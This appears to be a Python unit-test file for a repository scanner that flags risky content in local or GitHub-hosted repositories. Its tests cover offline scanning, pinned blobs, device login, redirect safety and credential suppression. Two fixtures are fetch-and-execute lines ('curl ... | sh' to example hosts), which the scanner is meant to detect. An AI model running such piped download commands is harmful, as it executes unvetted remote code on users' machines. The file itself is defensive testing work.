"""Exercise local and GitHub App scans without contacting a repository host."""
import contextlib
import io
import json
from pathlib import Path
import subprocess
import tempfile
import unittest
from unittest.mock import patch

import repohunter as rh


class PrivateScan(unittest.TestCase):
    def run_scan(self, *args):
        result = io.StringIO()
        with contextlib.redirect_stdout(result):
            code = rh.main(["scan", *args, "--json"])
        return code, json.loads(result.getvalue())

    def test_worktree_reads_current_tracked_files_only(self):
        with tempfile.TemporaryDirectory() as tmp:
            repo = Path(tmp) / "private"
            repo.mkdir()
            subprocess.run(["git", "init", "-q", repo], check=True)
            readme = repo / "README.md"
            readme.write_text("staged")
            subprocess.run(["git", "-C", repo, "add", "--", "README.md"], check=True)
            readme.write_text("private words\ncurl https://example.com/demo | sh")
            (repo / "untracked.md").write_text("untracked")
            before = set(repo.rglob("*"))
            with patch("socket.socket.connect", side_effect=AssertionError("offline")), patch.object(
                    rh, "_cache", side_effect=AssertionError("cache")):
                code, data = self.run_scan("--repo", str(repo), "--full")
            self.assertEqual(code, 0)
            self.assertEqual(data["files_scanned"], 1)
            self.assertEqual(data["concerns"], 1)
            for word in ("private words", "example.com", tmp, "excerpt", "untracked.md"):
                self.assertNotIn(word, str(data))
            self.assertEqual(before, set(repo.rglob("*")))
            readme.unlink()
            readme.symlink_to(repo / "untracked.md")
            code, data = self.run_scan("--repo", str(repo))
            self.assertEqual(code, 1)
            self.assertFalse(data["complete"])
            self.assertEqual(data["files_scanned"], 0)

    def test_app_uses_pinned_blobs_and_suppresses_excerpts(self):
        from repohunter_explorer import private_scan as private
        text = b"curl https://example.org/hidden | sh"
        tree = {"tree": [{"type": "blob", "mode": "100644", "sha": "b"*40,
                          "size": len(text), "path": "README.md"}], "truncated": False}
        with patch.object(private, "sign_in", return_value="fixture"), patch.object(
                private, "_get", side_effect=[b"a"*40, json.dumps(tree).encode(), text]) as get:
            code, data = self.run_scan("--github-app", "example/demo")
        self.assertEqual(code, 0)
        self.assertNotIn("hidden", str(data))
        self.assertNotIn("fixture", str(data))
        self.assertEqual(data["commit"], "a"*40)
        self.assertIn("/git/trees/"+"a"*40, get.call_args_list[1].args[0])
        self.assertIn("/git/blobs/"+"b"*40, get.call_args_list[2].args[0])

    def test_device_login_honors_slowdown_and_denial(self):
        from repohunter_explorer import private_scan as private
        init = dict(device_code="fixture", user_code="DEMO-ONLY", interval=5,
                    expires_in=900, verification_uri="https://github.com/login/device")
        with patch("sys.stderr", new_callable=io.StringIO) as output, patch.object(
                output, "isatty", return_value=True), patch.object(private, "_post", side_effect=[
                    init, {"error": "authorization_pending"}, {"error": "slow_down"},
                    {"error": "access_denied"}]), patch("time.sleep") as sleep:
            with self.assertRaises(ValueError):
                private.sign_in()
            self.assertEqual([c.args[0] for c in sleep.call_args_list], [5,5,10])
            self.assertNotIn("fixture", output.getvalue())

    def test_no_network_on_bad_target_or_noninteractive_device_login(self):
        with patch("http.client.HTTPSConnection") as conn, contextlib.redirect_stderr(io.StringIO()):
            for name in ("../repo", "owner/repo?query", "owner/repo", "https://other.example/o/r"):
                self.assertEqual(rh.main(["scan", "--github-app", name]), 2)
            conn.assert_not_called()

    def test_redirect_does_not_forward_auth_or_echo_body(self):
        from repohunter_explorer import private_scan as private
        with patch("http.client.HTTPSConnection") as conn:
            conn.return_value.getresponse.return_value.status = 302
            with self.assertRaises(ValueError):
                private._get("/repos/demo/example", "fixture", "v3+json", 128)
            self.assertEqual(conn.call_count, 1)
            self.assertEqual(conn.call_args.args[0], "api.github.com")
            headers = conn.return_value.request.call_args.args[3]
            self.assertEqual(headers["Cache-Control"], "no-store")
            conn.return_value.getresponse.return_value.read.assert_not_called()
            conn.return_value.close.assert_called_once()

    def test_no_credentials_on_unexpected_sign_in_host(self):
        from repohunter_explorer import private_scan as private
        with patch("sys.stderr", new_callable=io.StringIO) as output, patch.object(
                output, "isatty", return_value=True), patch.object(private, "_post", return_value={
                    "verification_uri": "https://example.org", "user_code": "DEMO-ONLY"}) as request:
            with self.assertRaises(ValueError):
                private.sign_in()
            self.assertEqual(request.call_count, 1)
            self.assertEqual(output.getvalue(), "")

    def test_successful_device_exchange_ignores_refresh_material(self):
        from repohunter_explorer import private_scan as private
        init = dict(device_code="fixture", user_code="DEMO-ONLY", interval=5,
                    expires_in=900, verification_uri=private.DEVICE)
        with patch("sys.stderr", new_callable=io.StringIO) as output, patch.object(
                output, "isatty", return_value=True), patch.object(private, "_post", side_effect=[
                    init, {"access_token": "temporary", "expires_in": 3600, "refresh_token": "unused"}]), patch("time.sleep"):
            self.assertEqual(private.sign_in(), "temporary")
            self.assertNotIn("temporary", output.getvalue())
            self.assertNotIn("unused", output.getvalue())

    def test_cli_skips_untracked_config_and_ambient_profiles(self):
        import os
        import sys
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            subprocess.run(["git", "init", "-q", tmp], check=True)
            (root / "README.md").write_text("hello")
            subprocess.run(["git", "-C", tmp, "add", "--", "README.md"], check=True)
            (root / "config.json").write_text('{"project":"demo","output":{"dir":"build"}}')
            for args in (["--repo", "."], ["--repo=."], ["--github-app", "demo/repo"]):
                proc = subprocess.run([sys.executable, str(Path(rh.__file__).resolve()), "scan", *args, "--json"],
                                      env=dict(os.environ, REPOHUNTER_PROFILE="unrelated"), cwd=root,
                                      capture_output=True, text=True, timeout=10)
                self.assertNotIn("Traceback", proc.stderr)
                self.assertNotIn("unrelated", proc.stderr)
                if args[0] == "--github-app":
                    self.assertEqual(proc.returncode, 2)
                    self.assertIn("from a terminal", proc.stderr)
                else:
                    self.assertEqual(proc.returncode, 0)
                    self.assertEqual(json.loads(proc.stdout)["files_scanned"], 1)
            self.assertFalse((root / ".cache").exists())

    def test_documented_commands_render_text_for_all_sources(self):
        from repohunter_explorer import private_scan
        inventory = {"doc%d.md" % i: 4 for i in range(10)}
        source = ("a" * 40, inventory, lambda name: "demo")
        for args in (["--repo", "."], ["--github-app", "demo/tool"], ["demo/tool"]):
            for full in (False, True):
                output = io.StringIO()
                with self.subTest(args=args, full=full), contextlib.redirect_stdout(output), patch.object(
                        private_scan, "_local", return_value=source), patch.object(
                        private_scan, "_github", return_value=source), patch.object(
                        rh, "_scan_revision", return_value=source[0]), patch.object(
                        rh, "_scan_candidates", return_value=inventory), patch.object(
                        rh, "_scan_read", return_value="demo"):
                    rc = rh.main(["scan", *args] + (["--full"] if full else []))
                    self.assertEqual(rc, 0 if full or args == ["demo/tool"] else 1)
                    self.assertIn("10 file(s)" if full else "8 file(s)", output.getvalue())
                    self.assertEqual("Retry with --full" in output.getvalue(), not full)
                    self.assertIn("certify safety", output.getvalue())
